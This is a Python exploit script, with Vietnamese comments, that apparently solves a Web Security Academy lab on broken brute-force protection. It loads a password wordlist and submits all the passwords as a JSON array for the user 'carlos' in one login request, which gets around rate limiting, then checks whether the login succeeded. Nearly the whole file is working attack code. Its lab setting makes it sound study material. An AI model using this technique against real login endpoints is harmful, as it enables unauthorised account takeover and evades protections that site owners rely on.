# python authentication_solution_6.py -t https://0a4400c803b69aff850e0eb500e50022.web-security-academy.net/ -U credentials\usernames.txt -P credentials\passwords.txt --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import sys
import json

class AuthenticationExploit:
    def __init__(self, target_url, usernames_wordlist, passwords_wordlist, proxy=None):
        self.url = target_url.rstrip('/')
        self.usernames_wordlist = usernames_wordlist
        self.passwords_wordlist = passwords_wordlist
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=False # Tự động follow redirect
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def open_file(self, path):
        try:
            with open(path, "r") as file:
                return [line.strip() for line in file.readlines()]
        except FileNotFoundError:
            print(f"[-] Không tìm thấy file: {path}")

    def login(self, username, password, headers=None, follow_redirects=False):
        login_url = f"{self.url}/login"

        json_data = {
            "username": username,
            "password": password,
        }

        res = self.session.post(login_url, json=json_data, headers=headers, follow_redirects=follow_redirects)
        
        return res



    def format_passwords(self):
        file_passwords = self.open_file(self.passwords_wordlist)
        
        # Tạo dict với password là array
        data = {
            "username": "carlos",
            "password": file_passwords
        }
        
        # In dạng JSON đẹp (indent=2)
        print(json.dumps(data, indent=2))
        return file_passwords


def main():
    parser = argparse.ArgumentParser(description="Lab: Broken brute-force protection, multiple credentials per request")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-U", "--usernames", required=True, help="Usernames wordlist")
    parser.add_argument("-P", "--passwords", required=True, help="Password wordlist")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.usernames, args.passwords, args.proxy)
    exploit_bot.format_passwords()
    res = exploit_bot.login(
        username="carlos",
        password=exploit_bot.format_passwords(),
        follow_redirects=True
    )
    if 'Log out' in res.text:
        print(f"[*] Solved lab!")
    
if __name__ == "__main__":
    main()
